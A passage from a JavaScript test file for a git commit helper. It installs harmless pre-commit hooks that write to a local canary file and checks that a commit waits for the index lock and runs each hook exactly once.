    "the commit waits for the lock and runs each hook once; a hook that fails with the lock text runs once",
    async () => {
      const clone = await makeClone();
      const canary = join(root, "canary-lock.txt").replaceAll("\\", "/");
      hook(clone, "pre-commit", `echo ran >> "${canary}"`);
      writeFileSync(join(clone, "README.md"), "# New\n");
      await cg(clone, ["add", "README.md"]);
      await hold(clone);
      expect((await commitIndex(clone, "New title")).commit).toBe(await cg(clone, ["rev-parse", "HEAD"]));
      expect(await cg(clone, ["log", "-1", "--format=%s"])).toBe("New title");
      expect(readFileSync(canary, "utf8")).toBe("ran\n");

      hook(clone, "pre-commit", `echo ran >> "${canary}"\necho "fatal: Unable to create 'x/index.lock': File exists." >&2\nexit 1`);
      writeFileSync(join(clone, "README.md"), "# Newer\n");
      await cg(clone, ["add", "README.md"]);
      await expect(commitIndex(clone, "Newer title")).rejects.toThrow(LOCKED);
      expect(readFileSync(canary, "utf8")).toBe("ran\nran\n");
    },
    SLOW,
  );
});
